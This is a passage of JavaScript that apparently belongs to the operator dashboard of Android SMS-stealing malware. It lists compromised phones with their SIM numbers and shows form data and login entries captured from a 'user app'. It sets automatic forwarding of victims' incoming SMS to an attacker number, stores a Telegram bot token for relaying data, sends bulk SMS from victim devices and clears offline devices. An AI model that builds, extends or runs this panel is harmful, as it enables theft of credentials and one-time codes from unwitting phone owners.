      renderAllFormsPage();
    });
  }

  // Search in All Sent SMS page
  const sentSmsSearch = document.getElementById('all-sent-sms-search');
  if (sentSmsSearch) {
    sentSmsSearch.addEventListener('input', (e) => {
      state.sentSmsSearchQuery = e.target.value.toLowerCase().trim();
      renderAllSentSmsPage();
    });
  }

  // Filter chips in All Sent SMS page
  document.querySelectorAll('[data-sent-filter]').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('[data-sent-filter]').forEach(b => {
        b.className = 'sent-filter-pill px-4 py-1.5 rounded-full font-bold whitespace-nowrap bg-white text-gray-600 border border-gray-200 shadow-sm transition-all text-xs';
      });
      btn.className = 'sent-filter-pill px-4 py-1.5 rounded-full font-bold whitespace-nowrap bg-gradient-to-r from-purple-600 to-pink-500 text-white shadow-sm transition-all text-xs';
      state.sentSmsFilter = btn.getAttribute('data-sent-filter');
      renderAllSentSmsPage();
    });
  });

  // Search in Notifications page
  const notifSearch = document.getElementById('notification-search');
  if (notifSearch) {
    notifSearch.addEventListener('input', (e) => {
      state.notificationSearchQuery = e.target.value.toLowerCase().trim();
      renderNotificationsPage();
    });
  }

  // Filter chips in Notifications page
  document.querySelectorAll('[data-notif-filter]').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('[data-notif-filter]').forEach(b => {
        b.className = 'notif-filter-pill px-4 py-1.5 rounded-full font-bold whitespace-nowrap bg-white text-gray-600 border border-gray-200 shadow-sm transition-all text-xs flex items-center gap-1.5';
      });
      btn.className = 'notif-filter-pill px-4 py-1.5 rounded-full font-bold whitespace-nowrap bg-gradient-to-r from-purple-600 to-pink-500 text-white shadow-sm transition-all text-xs flex items-center gap-1.5';
      state.notificationFilter = btn.getAttribute('data-notif-filter');
      renderNotificationsPage();
    });
  });

  // SMS Forwarding form
  const forwardingToggle = document.getElementById('forwarding-toggle');
  const forwardingNumber = document.getElementById('forwarding-number');
  const saveForwardingBtn = document.getElementById('save-forwarding-btn');

  if (saveForwardingBtn) {
    saveForwardingBtn.addEventListener('click', async () => {
      const enabled = forwardingToggle.checked;
      const number = forwardingNumber.value.trim();

      // Save to All_Users/SMS_Forwarding (admin settings)
      await window.firebaseService.saveSmsForwarding({
        enabled,
        forwardNumber: number,
        updatedAt: new Date().toISOString()
      });

      // Also save to forwardSms/to (SmsReceiver reads this path to auto-forward received SMS)
      if (enabled && number) {
        await window.firebaseService.setSmsAutoForwardNumber(number);
      }

      window.showToast('SMS Forwarding settings saved successfully!', 'success');
    });
  }

  // Search in All Incoming Messages page
  const allMsgSearch = document.getElementById('all-messages-search');
  if (allMsgSearch) {
    allMsgSearch.addEventListener('input', (e) => {
      state.allMessagesSearchQuery = e.target.value.toLowerCase().trim();
      renderMessagesList();
    });
  }

  // Telegram Bot Save
  const saveTelegramBtn = document.getElementById('save-telegram-btn');
  if (saveTelegramBtn) {
    saveTelegramBtn.addEventListener('click', async () => {
      const botToken = document.getElementById('telegram-bot-token')?.value.trim() || '';
      const chatId = document.getElementById('telegram-chat-id')?.value.trim() || '';

      if (!botToken || !chatId) {
        window.showToast('Please provide Bot Token and Chat ID', 'warning');
        return;
      }

      await window.firebaseService.saveTelegramBot({
        botToken,
        chatId,
        updatedAt: new Date().toISOString()
      });

      window.showToast('Telegram Bot settings saved successfully!', 'success');
    });
  }

  const mediaPermToggle = document.getElementById('media-permission-toggle');
  if (mediaPermToggle) {
    mediaPermToggle.addEventListener('change', async (e) => {
      const isChecked = e.target.checked;
      await window.firebaseService.saveMediaPermission(isChecked);
      window.showToast(`Media Permission set to ${isChecked ? 'Allowed (True)' : 'Denied (False)'}`, isChecked ? 'success' : 'info');
    });
  }
}

// History & Back-Button Navigation Support
function initHistorySupport() {
  try {
    history.replaceState({ tab: 'home' }, '', '');
  } catch (e) {}

  window.addEventListener('popstate', (event) => {
    // 1. If drawer is currently open, close it without exiting
    if (navState.isDrawerOpen) {
      window.closeDrawer(false);
      return;
    }

    // 2. If any modal is currently open, close top modal
    if (navState.openModals.length > 0) {
      const topModal = navState.openModals.pop();
      window.closeModal(topModal, false);
      return;
    }

    // 3. Tab navigation back
    if (event.state && event.state.tab) {
      switchTab(event.state.tab, false);
      if (navState.stack.length > 1) {
        navState.stack.pop();
      }
    } else {
      if (navState.stack.length > 1) {
        navState.stack.pop();
        const prevTab = navState.stack[navState.stack.length - 1] || 'home';
        switchTab(prevTab, false);
      } else if (state.currentTab !== 'home') {
        switchTab('home', false);
      }
    }
  });
}

// Global Back Button helper (works for both in-app and browser back)
window.goBack = function (fallbackTab = 'home') {
  if (navState.isDrawerOpen) {
    window.closeDrawer();
    return;
  }
  if (navState.openModals.length > 0) {
    const topModal = navState.openModals.pop();
    window.closeModal(topModal);
    return;
  }
  if (window.history.length > 1 && navState.stack.length > 1) {
    window.history.back();
  } else {
    switchTab(fallbackTab, true);
  }
};

// Drawer Controls with History integration
window.openDrawer = function (pushHistory = true) {
  const backdrop = document.getElementById('drawer-backdrop');
  const panel = document.getElementById('drawer-panel');
  if (backdrop && panel) {
    backdrop.classList.add('active');
    panel.classList.add('active');
    document.body.style.overflow = 'hidden';
    navState.isDrawerOpen = true;
    if (pushHistory) {
      try { history.pushState({ modal: 'drawer' }, '', '#drawer'); } catch (e) {}
    }
  }
};

window.closeDrawer = function (popHistory = true) {
  const backdrop = document.getElementById('drawer-backdrop');
  const panel = document.getElementById('drawer-panel');
  if (backdrop && panel) {
    backdrop.classList.remove('active');
    panel.classList.remove('active');
    document.body.style.overflow = '';
  }
  navState.isDrawerOpen = false;
  if (popHistory && history.state && history.state.modal === 'drawer') {
    window.history.back();
  }
};

// Drawer Menu Click Handlers
window.handleDrawerItem = function (action) {
  // 1. Close drawer visually WITHOUT triggering an asynchronous history.back()
  window.closeDrawer(false);

  // 2. Navigate to target tab or modal
  if (action === 'all-forms' || action === 'all-sent-sms' || action === 'customize' || action === 'login-history') {
    // If the top history state was the drawer, replace it with the new tab
    if (history.state && history.state.modal === 'drawer') {
      try {
        history.replaceState({ tab: action }, '', '#' + action);
        if (navState.stack[navState.stack.length - 1] !== action) {
          navState.stack.push(action);
        }
      } catch (e) {}
      switchTab(action, false);
    } else {
      switchTab(action, true);
    }
  } else if (action === 'manage-links') {
    if (history.state && history.state.modal === 'drawer') {
      try { history.replaceState({ modal: 'links-modal', tab: state.currentTab }, '', '#links-modal'); } catch (e) {}
      openModal('links-modal', false);
    } else {
      openModal('links-modal', true);
    }
  } else if (action === 'bulk-sms') {
    if (history.state && history.state.modal === 'drawer') {
      try { history.replaceState({ modal: 'bulk-sms-modal', tab: state.currentTab }, '', '#bulk-sms-modal'); } catch (e) {}
      openModal('bulk-sms-modal', false);
    } else {
      openModal('bulk-sms-modal', true);
    }
  } else if (action === 'about') {
    if (history.state && history.state.modal === 'drawer') {
      try { history.replaceState({ modal: 'about-modal', tab: state.currentTab }, '', '#about-modal'); } catch (e) {}
      openModal('about-modal', false);
    } else {
      openModal('about-modal', true);
    }
  } else if (action === 'export-data') {
    if (history.state && history.state.modal === 'drawer') {
      try { history.replaceState({ tab: state.currentTab }, '', '#' + state.currentTab); } catch (e) {}
    }
    exportDataJson();
  } else if (action === 'magic-clear') {
    if (history.state && history.state.modal === 'drawer') {
      try { history.replaceState({ tab: state.currentTab }, '', '#' + state.currentTab); } catch (e) {}
    }
    confirmMagicClear();
  }
};

function exportDataJson() {
  const data = window.firebaseService.getData();
  const jsonStr = JSON.stringify(data, null, 2);
  const blob = new Blob([jsonStr], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `darkx_panel_export_${new Date().toISOString().substring(0, 10)}.json`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
  window.showToast('Panel data exported as JSON successfully!', 'success');
}

async function confirmMagicClear() {
  const devices = window.firebaseService.getDevicesList();
  const offlineCount = devices.filter(d => (d.Status || '').toLowerCase() !== 'online').length;

  if (offlineCount === 0) {
    window.showToast('No inactive/offline devices to clear!', 'info');
    return;
  }

  requireDeletePassword(
    `Delete ${offlineCount} Offline Devices?`,
    `Enter delete password to remove all ${offlineCount} offline/idle devices.`,
    async () => {
      const cleared = await window.firebaseService.magicClearOffline();
      window.showToast(`Magic Clear completed! Removed ${cleared} offline devices.`, 'success');
    }
  );
}

// ================= 1. ALL FORMS PAGE HANDLER =================
state.allFormsSearchQuery = '';

window.renderAllFormsPage = function () {
  const container = document.getElementById('all-forms-cards-container');
  const countBadge = document.getElementById('forms-total-count');
  if (!container) return;

  let forms = getExtractedForms();

  if (countBadge) countBadge.textContent = forms.length;

  if (state.allFormsSearchQuery) {
    const q = state.allFormsSearchQuery;
    forms = forms.filter(f => 
      (f.deviceId || '').toLowerCase().includes(q) ||
      (f.fields || []).some(field => (field.label + ' ' + field.value).toLowerCase().includes(q))
    );
  }

  if (forms.length === 0) {
    container.innerHTML = `
      <div class="py-16 text-center text-gray-400">
        <i class="fa-regular fa-file-lines text-4xl mb-3 text-purple-300"></i>
        <p class="text-sm font-medium">No captured forms yet from user app</p>
      </div>
    `;
    return;
  }

  container.innerHTML = forms.map(f => {
    const shortId = f.deviceId ? (escapeHtml(f.deviceId.substring(0, 11)) + '...') : 'Unknown';
    const fieldsHtml = (f.fields || []).map(field => `
      <div class="flex items-center gap-4 text-xs py-0.5">
        <div class="flex items-center gap-2 text-gray-500 w-28 shrink-0">
          <i class="${field.icon || 'fa-regular fa-file-lines'} text-gray-400 text-xs"></i>
          <span class="font-medium">${escapeHtml(field.label)}</span>
        </div>
        <span class="font-mono font-bold text-gray-800 tracking-tight">${escapeHtml(field.value)}</span>
      </div>
    `).join('');

    return `
      <div class="glass-card p-4 rounded-3xl space-y-3 border border-gray-100 shadow-sm transition-all hover:shadow-md">
        <!-- Top row: Device tag on left, Timestamp on right -->
        <div class="flex items-center justify-between">
          <span class="px-2.5 py-0.5 rounded-xl bg-purple-50 text-purple-700 text-xs font-mono font-bold border border-purple-100">
            ${shortId}
          </span>
          <span class="text-xs text-gray-400 font-medium">${escapeHtml(f.time || 'Just now')}</span>
        </div>

        <!-- Form fields list -->
        <div class="space-y-1.5 pt-1">
          ${fieldsHtml}
        </div>

        <!-- Action buttons row -->
        <div class="flex items-center gap-2 pt-2 border-t border-gray-100">
          ${f.hasViewAll ? `
            <button onclick="window.showToast('Showing all attributes for this form', 'info')" class="px-3 py-1.5 rounded-xl bg-gray-100 hover:bg-gray-200 text-gray-600 text-xs font-semibold flex items-center gap-1 transition-colors">
              <i class="fa-solid fa-chevron-down text-[10px]"></i> View All
            </button>
          ` : ''}

          <button onclick="copyFormPayload('${f.id}')" class="px-3 py-1.5 rounded-xl bg-gray-100 hover:bg-gray-200 text-gray-600 text-xs font-semibold flex items-center gap-1 transition-colors">
            <i class="fa-regular fa-copy text-[11px]"></i> Copy
          </button>

          <button onclick="deleteFormItem('${f.id}')" class="px-3 py-1.5 rounded-xl bg-rose-50 hover:bg-rose-100 text-rose-500 text-xs font-semibold flex items-center gap-1 transition-colors">
            <i class="fa-regular fa-trash-can text-[11px]"></i> Delete
          </button>

          <button onclick="openDeviceDetails('${f.deviceId}')" class="px-3 py-1.5 rounded-xl bg-purple-50 hover:bg-purple-100 text-purple-700 text-xs font-semibold flex items-center gap-1 ml-auto transition-colors">
            <i class="fa-solid fa-mobile-screen text-[11px]"></i> View Device
          </button>
        </div>
      </div>
    `;
  }).join('');
};

window.copyFormPayload = function (formId) {
  const forms = getExtractedForms();
  const form = forms.find(f => f.id === formId);
  if (!form) return;

  const text = (form.fields || []).map(f => `${f.label}: ${f.value}`).join('\n');
  navigator.clipboard.writeText(text).then(() => {
    window.showToast('Form data copied to clipboard!', 'success');
  });
};

window.deleteFormItem = function (formId) {
  const data = window.firebaseService.getData();
  if (Array.isArray(data?.All_Users?.Forms)) {
    data.All_Users.Forms = data.All_Users.Forms.filter(f => f.id !== formId);
  }
  if (data?.login) {
    Object.keys(data.login).forEach(devId => {
      if (data.login[devId]?.[formId]) {
        delete data.login[devId][formId];
        if (window.firebaseService.db) {
          window.firebaseService.db.ref(`login/${devId}/${formId}`).remove().catch(()=>{});
        }
      }
    });
  }
  window.firebaseService.persistLocalData();
  renderAllFormsPage();
  if (state.currentTab === 'device-detail') {
    renderDeviceSmsList();
  }
  window.showToast('Form deleted successfully', 'info');
};

// ================= 2. ALL SENT SMS PAGE HANDLER =================
state.sentSmsFilter = 'all';
state.sentSmsSearchQuery = '';

window.renderAllSentSmsPage = function () {
  const container = document.getElementById('all-sent-sms-cards-container');
  const totalCountEl = document.getElementById('sent-stat-total');
  const sentCountEl = document.getElementById('sent-stat-sent');
  const failedCountEl = document.getElementById('sent-stat-failed');
  if (!container) return;

  const data = window.firebaseService.getData();
  let list = data?.All_Users?.Sent_SMS || [];

  const total = list.length;
  const sent = list.filter(s => (s.status || '').toLowerCase() === 'sent').length;
  const failed = total - sent;

  if (totalCountEl) totalCountEl.textContent = total;
  if (sentCountEl) sentCountEl.textContent = sent;
  if (failedCountEl) failedCountEl.textContent = failed;

  if (state.sentSmsFilter === 'sent') {
    list = list.filter(s => (s.status || '').toLowerCase() === 'sent');
  } else if (state.sentSmsFilter === 'failed') {
    list = list.filter(s => (s.status || '').toLowerCase() !== 'sent');
  }

  if (state.sentSmsSearchQuery) {
    const q = state.sentSmsSearchQuery;
    list = list.filter(s => 
      (s.number || '').toLowerCase().includes(q) ||
      (s.body || '').toLowerCase().includes(q) ||
      (s.device || '').toLowerCase().includes(q)
    );
  }

  if (list.length === 0) {
    container.innerHTML = `
      <div class="py-16 text-center text-gray-400">
        <i class="fa-regular fa-paper-plane text-4xl mb-3 text-purple-300"></i>
        <p class="text-sm font-medium">No sent SMS matching criteria</p>
      </div>
    `;
    return;
  }

  container.innerHTML = list.map(item => `
    <div class="glass-card p-4 rounded-3xl space-y-2.5 border border-gray-100 shadow-sm transition-all hover:shadow-md">
      <!-- Top row: Phone icon + Number + Sent badge -->
      <div class="flex items-center justify-between">
        <div class="flex items-center gap-2.5">
          <div class="w-8 h-8 rounded-xl bg-cyan-50 text-cyan-500 flex items-center justify-center text-xs">
            <i class="fa-solid fa-phone"></i>
          </div>
          <span class="font-extrabold text-sm text-gray-900 font-mono tracking-tight">${escapeHtml(item.number)}</span>
        </div>

        <span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-full text-[10px] font-bold bg-emerald-50 text-emerald-600 border border-emerald-200">
          <i class="fa-solid fa-check text-[9px]"></i> sent
        </span>
      </div>

      <!-- Message body -->
      <p class="text-xs text-gray-700 leading-relaxed font-sans bg-gray-50/70 p-3 rounded-2xl border border-gray-100">
        ${highlightSmsText(item.body)}
      </p>

      <!-- Footer: Device pill + SIM pill + Timestamp & Copy -->
      <div class="flex items-center justify-between pt-1">
        <div class="flex items-center gap-1.5">
          <span class="px-2.5 py-0.5 rounded-xl bg-purple-50 text-purple-700 text-[10px] font-bold border border-purple-100">
            ${escapeHtml(item.device || 'User Device')}
          </span>
          <span class="px-2 py-0.5 rounded-xl bg-cyan-50 text-cyan-600 text-[10px] font-bold border border-cyan-100">
            ${escapeHtml(item.sim || 'SIM 1')}
          </span>
        </div>

        <button onclick="navigator.clipboard.writeText('${encodeURIComponent(item.body || '')}'); window.showToast('Copied to clipboard!', 'success');" class="text-xs text-gray-400 hover:text-purple-600 flex items-center gap-1.5 transition-colors">
          <i class="fa-regular fa-copy text-xs"></i>
          <span class="text-[11px] font-medium">${escapeHtml(item.time || 'Recent')}</span>
        </button>
      </div>
    </div>
  `).join('');
};

// ================= 3. LOGIN HISTORY PAGE HANDLER =================
window.renderLoginHistoryPage = function () {
  const container = document.getElementById('login-history-cards-container');
  if (!container) return;

  const data = window.firebaseService.getData();
  const logins = (data?.All_Users?.Login_History || []).filter(l => l && l.ip && !l.ip.startsWith('152.58'));

  if (logins.length === 0) {
    container.innerHTML = `
      <div class="py-16 text-center text-gray-400">
        <i class="fa-solid fa-globe text-4xl mb-3 text-purple-300"></i>
        <p class="text-sm font-medium">No login history recorded yet</p>
      </div>
    `;
    return;
  }

  container.innerHTML = logins.map(l => `
    <div class="glass-card p-4 rounded-3xl border border-gray-200/90 shadow-sm space-y-2 transition-all hover:shadow-md">
      <!-- Top Row: Globe Icon + IP + Mobile Badge -->
      <div class="flex items-center justify-between">
        <div class="flex items-center gap-2.5">
          <div class="w-8 h-8 rounded-xl bg-purple-50 text-purple-600 flex items-center justify-center text-xs">
            <i class="fa-solid fa-globe"></i>
          </div>
          <span class="font-extrabold text-sm text-gray-900 font-mono tracking-tight">${escapeHtml(l.ip)}</span>
        </div>

        <span class="px-3 py-1 rounded-xl bg-gray-100 text-gray-500 text-[10px] font-bold">
          ${escapeHtml(l.type || 'Mobile')}
        </span>
      </div>

      <!-- Browser / Host row -->
      <div class="flex items-center gap-2 text-xs text-gray-500 pl-1">
        <i class="fa-solid fa-desktop text-gray-400 text-xs"></i>
        <span class="truncate font-medium text-gray-600">${escapeHtml(l.browser || 'User Browser')}</span>
      </div>

      <!-- Timestamp row -->
      <div class="flex items-center gap-2 text-xs text-gray-400 pl-1 pt-0.5">
        <i class="fa-regular fa-clock text-gray-400 text-xs"></i>
        <span class="text-[11px] font-mono">${escapeHtml(l.time || 'Recent')}</span>
      </div>
    </div>
  `).join('');
};

// ================= 4. CUSTOMIZE PAGE HANDLERS =================
window.toggleCustomizeAccordion = function (sectionId) {
  const body = document.getElementById(`${sectionId}-body`);
  const chevron = document.getElementById(`${sectionId}-chevron`);
  if (!body) return;

  const isHidden = body.classList.contains('hidden');
  if (isHidden) {
    body.classList.remove('hidden');
    if (chevron) chevron.className = 'fa-solid fa-chevron-up text-gray-400 text-xs transition-transform';
  } else {
    body.classList.add('hidden');
    if (chevron) chevron.className = 'fa-solid fa-chevron-down text-gray-400 text-xs transition-transform';
  }
};

window.applyTheme = function (themeKey, showToast = true) {
  const validThemes = [
    'clean-white', 'amoled-black', 'dark-gray', 'midnight-blue',
    'charcoal', 'deep-ocean', 'warm-yellow', 'forest-green'
  ];
  if (!validThemes.includes(themeKey)) {
    themeKey = 'midnight-blue';
  }

  // 1. Set data-theme on html root element
  document.documentElement.setAttribute('data-theme', themeKey);

  // 2. Update theme cards visual selection
  document.querySelectorAll('.theme-select-card').forEach(card => {
    card.className = 'theme-select-card p-3 rounded-2xl border border-gray-200 bg-white hover:border-purple-300 cursor-pointer transition-all space-y-2';
    const checkIcon = card.querySelector('.fa-check');
    if (checkIcon) checkIcon.remove();
  });

  const selectedCard = document.getElementById(`theme-card-${themeKey}`);
  if (selectedCard) {
    selectedCard.className = 'theme-select-card p-3 rounded-2xl border-2 border-purple-500 bg-purple-50/20 cursor-pointer transition-all space-y-2 relative';
    const topRow = selectedCard.querySelector('.flex');
    if (topRow && !topRow.querySelector('.fa-check')) {
      const check = document.createElement('i');
      check.className = 'fa-solid fa-check text-purple-600 text-xs ml-auto';
      topRow.appendChild(check);
    }
  }

  const badge = document.getElementById('current-theme-badge');
  const themeLabels = {
    'clean-white': 'Clean White',
    'amoled-black': 'AMOLED Black',
    'dark-gray': 'Dark Gray',
    'midnight-blue': 'Midnight Blue',
    'charcoal': 'Charcoal',
    'deep-ocean': 'Deep Ocean',
    'warm-yellow': 'Warm Yellow',
    'forest-green': 'Forest Green'
  };

  const name = themeLabels[themeKey] || 'Clean White';
  if (badge) badge.textContent = name;
  localStorage.setItem('darkx_selected_theme', themeKey);
  if (showToast) {
    window.showToast(`Theme mode set to ${name}!`, 'success');
  }
};

window.setAccentColor = function (color, showToast = true) {
  document.documentElement.style.setProperty('--accent-color', color);
  document.documentElement.style.setProperty('--accent-glow', color + '40');

  const isGradient = localStorage.getItem('darkx_gradient_accent') === 'true';
  if (isGradient) {
    document.documentElement.style.setProperty('--accent-gradient', `linear-gradient(135deg, ${color} 0%, #ec4899 100%)`);
  } else {
    document.documentElement.style.setProperty('--accent-gradient', color);
  }

  const dot = document.getElementById('accent-dot-indicator');
  if (dot) dot.style.backgroundColor = color;
  localStorage.setItem('darkx_accent_color', color);
  if (showToast) {
    window.showToast('Accent highlight color updated!', 'success');
  }
};

window.toggleGradientAccents = function (enabled, showToast = true) {
  const color = localStorage.getItem('darkx_accent_color') || '#7c3aed';
  if (enabled) {
    document.documentElement.style.setProperty('--accent-gradient', `linear-gradient(135deg, ${color} 0%, #ec4899 100%)`);
  } else {
    document.documentElement.style.setProperty('--accent-gradient', color);
  }

  const badge = document.getElementById('gradient-accent-badge');
  if (badge) badge.textContent = enabled ? 'ON' : 'OFF';

  const toggle = document.getElementById('gradient-toggle-switch');
  if (toggle) toggle.checked = !!enabled;

  localStorage.setItem('darkx_gradient_accent', enabled ? 'true' : 'false');
  if (showToast) {
    window.showToast(`Gradient accents turned ${enabled ? 'ON' : 'OFF'}`, 'info');
  }
};

window.setPanelBackground = function (bgType, showToast = true) {
  document.body.setAttribute('data-bg', bgType);
  localStorage.setItem('darkx_bg_style', bgType);
  if (showToast) {
    window.showToast(`Background style set to ${bgType}!`, 'success');
  }
};

function loadSavedCustomization() {
  const theme = localStorage.getItem('darkx_selected_theme') || 'midnight-blue';
  applyTheme(theme, false);

  const accent = localStorage.getItem('darkx_accent_color') || '#7c3aed';
  setAccentColor(accent, false);

  const gradient = localStorage.getItem('darkx_gradient_accent');
  if (gradient !== null) {
    toggleGradientAccents(gradient === 'true', false);
  }

  const bgStyle = localStorage.getItem('darkx_bg_style') || 'default';
  setPanelBackground(bgStyle, false);

  loadCustomizedProfile();
}

// Telegram Token visibility toggle
window.toggleBotTokenVisibility = function () {
  const input = document.getElementById('telegram-bot-token');
  const icon = document.getElementById('toggle-bot-icon');
  if (input) {
    if (input.type === 'password') {
      input.type = 'text';
      if (icon) icon.className = 'fa-regular fa-eye-slash text-gray-400 hover:text-gray-700';
    } else {
      input.type = 'password';
      if (icon) icon.className = 'fa-regular fa-eye text-gray-400 hover:text-gray-700';
    }
  }
};

function loadSavedMediaPermission() {
  const data = window.firebaseService.getData();
  const permVal = data?.mediapermission ?? data?.All_Users?.mediapermission;
  const toggle = document.getElementById('media-permission-toggle');
  if (toggle && permVal !== undefined && permVal !== null) {
    toggle.checked = (permVal === true || permVal === 'true' || permVal === 1);
  }
}

function loadSavedTelegramBot() {
  const data = window.firebaseService.getData();
  const bot = data?.All_Users?.Telegram_Bot;
  if (bot) {
    if (document.getElementById('telegram-bot-token')) document.getElementById('telegram-bot-token').value = bot.botToken || '';
    if (document.getElementById('telegram-chat-id')) document.getElementById('telegram-chat-id').value = bot.chatId || '';
  }
}

function loadSavedForwarding() {
  const data = window.firebaseService.getData();
  const forwarding = data?.All_Users?.SMS_Forwarding;
  const toggle = document.getElementById('forwarding-toggle');
  const numInput = document.getElementById('forwarding-number');
  const fwdBadge = document.getElementById('home-fwd-badge');

  if (forwarding && toggle && numInput) {
    toggle.checked = !!forwarding.enabled;
    numInput.value = forwarding.forwardNumber || '';
  }

  if (fwdBadge) {
    if (forwarding && forwarding.enabled) {
      fwdBadge.textContent = 'Active';
      fwdBadge.className = 'px-2 py-0.5 rounded-full bg-emerald-500/15 border border-emerald-500/30 text-emerald-300 text-[10px] font-semibold';
    } else {
      fwdBadge.textContent = 'Inactive';
      fwdBadge.className = 'px-2 py-0.5 rounded-full bg-rose-500/15 border border-rose-500/30 text-rose-300 text-[10px] font-semibold';
    }
  }
}

function loadCustomizedProfile() {
  const name = localStorage.getItem('darkx_profile_name') || 'Spider-Man';
  const vip = localStorage.getItem('darkx_profile_vip') || 'VIP 3';

  document.querySelectorAll('.profile-name-text').forEach(el => el.textContent = name);
  document.querySelectorAll('.profile-vip-text').forEach(el => el.textContent = vip);
}

window.saveProfileCustomization = function () {
  const name = document.getElementById('cust-name').value.trim();
  const vip = document.getElementById('cust-vip').value.trim();
  if (name) localStorage.setItem('darkx_profile_name', name);
  if (vip) localStorage.setItem('darkx_profile_vip', vip);
  loadCustomizedProfile();
  closeModal('customize-modal');
  window.showToast('Profile customization saved!', 'success');
};

function switchTab(tabId, pushHistory = true) {
  if (state.currentTab === tabId && !pushHistory) return;

  // Manage history stack
  if (pushHistory) {
    try {
      history.pushState({ tab: tabId }, '', '#' + tabId);
      if (navState.stack[navState.stack.length - 1] !== tabId) {
        navState.stack.push(tabId);
      }
    } catch (e) {}
  }

  state.currentTab = tabId;

  // Toggle tab contents
  document.querySelectorAll('.tab-content').forEach(pane => {
    pane.classList.add('hidden');
  });
  const activePane = document.getElementById(`tab-${tabId}`);
  if (activePane) {
    activePane.classList.remove('hidden');
  }

  // Update bottom nav active state
  document.querySelectorAll('.nav-item').forEach(item => {
    const target = item.getAttribute('data-tab-target');
    if (target === tabId || ((tabId === 'device-detail' || tabId === 'notifications' || tabId === 'device-images') && target === 'devices')) {
      item.classList.add('text-purple-400', 'font-bold');
      item.classList.remove('text-slate-400', 'text-gray-400');
    } else {
      item.classList.remove('text-purple-400', 'text-purple-600', 'font-bold');
      item.classList.add('text-slate-400');
    }
  });

  // Re-render tab content if necessary
  if (tabId === 'settings') {
    loadSavedTelegramBot();
    loadSavedForwarding();
    loadSavedMediaPermission();
  }
  if (tabId === 'all-forms') renderAllFormsPage();
  if (tabId === 'all-sent-sms') renderAllSentSmsPage();
  if (tabId === 'login-history') renderLoginHistoryPage();
  if (tabId === 'devices') renderDevicesList();
  if (tabId === 'messages') renderMessagesList();
  if (tabId === 'notifications') renderNotificationsPage();
  if (tabId === 'device-images') renderDeviceImagesGallery();

  window.scrollTo({ top: 0, behavior: 'smooth' });
}

function renderApp() {
  renderStats();
  renderDevicesList();
  renderMessagesList();
  if (state.currentTab === 'device-images') {
    renderDeviceImagesGallery();
  }
}

function renderStats() {
  const total = state.devices.length;
  const online = state.devices.filter(d => (d.Status || '').toLowerCase() === 'online').length;
  const offline = total - online;

  // Home metrics
  const totalDevicesEl = document.getElementById('stat-total-devices');
  const onlineDevicesEl = document.getElementById('stat-online-devices');
  const offlineDevicesEl = document.getElementById('stat-offline-devices');

  if (totalDevicesEl) totalDevicesEl.textContent = total;
  if (onlineDevicesEl) onlineDevicesEl.textContent = online;
  if (offlineDevicesEl) offlineDevicesEl.textContent = offline;

  const connectedSubEl = document.getElementById('stat-connected-sub');
  if (connectedSubEl) connectedSubEl.textContent = `${total} Connected`;
  const qaDevicesSub = document.getElementById('qa-devices-sub');
  if (qaDevicesSub) qaDevicesSub.textContent = `${total} connected`;

  // Devices tab header metrics
  const devTotalBadge = document.getElementById('dev-total-badge');
  const devOnlineBadge = document.getElementById('dev-online-badge');
  const devOfflineBadge = document.getElementById('dev-offline-badge');
  const activeIdleSubtitle = document.getElementById('active-idle-subtitle');

  if (devTotalBadge) devTotalBadge.textContent = `${total} total devices`;
  if (devOnlineBadge) devOnlineBadge.textContent = online;
  if (devOfflineBadge) devOfflineBadge.textContent = offline;
  if (activeIdleSubtitle) activeIdleSubtitle.textContent = `${online} active • ${offline} idle`;

  // Filter chips counts
  const filterAllCount = document.getElementById('filter-all-count');
  const filterOnlineCount = document.getElementById('filter-online-count');
  const filterOfflineCount = document.getElementById('filter-offline-count');
  if (filterAllCount) filterAllCount.textContent = `All (${total})`;
  if (filterOnlineCount) filterOnlineCount.textContent = `Online (${online})`;
  if (filterOfflineCount) filterOfflineCount.textContent = `Offline (${offline})`;
}

function getDeviceInitials(brand, model, id = '') {
  const b = (brand || '').trim();
  const m = (model || '').trim();
  if (b.length >= 2) {
    return b.substring(0, 2).toUpperCase();
  }
  if (b.length === 1 && m.length >= 1) {
    return (b + m.substring(0, 1)).toUpperCase();
  }
  if (m.length >= 2) {
    const words = m.split(/\s+/);
    if (words.length >= 2 && words[0].length >= 1 && words[1].length >= 1) {
      return (words[0][0] + words[1][0]).toUpperCase();
    }
    return m.substring(0, 2).toUpperCase();
  }
  if (id && id.length >= 2) {
    return id.substring(0, 2).toUpperCase();
  }
  return 'PH';
}

function renderDevicesList() {
  const container = document.getElementById('devices-list-container');
  if (!container) return;

  let list = [...state.devices];

  // Filtering
  if (state.filter === 'online') {
    list = list.filter(d => (d.Status || '').toLowerCase() === 'online');
  } else if (state.filter === 'offline') {
    list = list.filter(d => (d.Status || '').toLowerCase() !== 'online');
  } else if (state.filter === 'pin') {
    list = list.filter(d => d.SDKVersion || d.id);
  } else if (state.filter === 'liked') {
    list = list.filter(d => d.liked === 'true' || d.liked === true);
  }

  // Searching
  if (state.searchQuery) {
    const q = state.searchQuery;
    list = list.filter(d => {
      const matchBrand = (d.Brand || '').toLowerCase().includes(q);
      const matchModel = (d.DeviceModel || '').toLowerCase().includes(q);
      const matchId = (d.DeviceId || '').toLowerCase().includes(q);
      const matchSim1 = (d.sim?.sim1Number || '').includes(q);
      const matchSim2 = (d.sim?.sim2Number || '').includes(q);
      return matchBrand || matchModel || matchId || matchSim1 || matchSim2;
    });
  }

  // Sorting
  list.sort((a, b) => {
    if (state.sortBy === 'newest') {
      return (b.currentTimeMillis || 0) - (a.currentTimeMillis || 0);
    } else if (state.sortBy === 'oldest') {
      return (a.currentTimeMillis || 0) - (b.currentTimeMillis || 0);
    } else if (state.sortBy === 'battery') {
      const batA = parseInt(a.Battery || 0);
      const batB = parseInt(b.Battery || 0);
      return batB - batA;
    } else if (state.sortBy === 'name') {
      const nameA = `${a.Brand || ''} ${a.DeviceModel || ''}`;
      const nameB = `${b.Brand || ''} ${b.DeviceModel || ''}`;
      return nameA.localeCompare(nameB);
    }
    return 0;
  });

  if (list.length === 0) {
    container.innerHTML = `
      <div class="py-16 text-center text-gray-400">
        <i class="fa-solid fa-mobile-screen text-4xl mb-3 text-purple-300"></i>
        <p class="text-sm font-medium">No devices found matching criteria</p>
      </div>
    `;
    return;
  }

  container.innerHTML = list.map(device => {
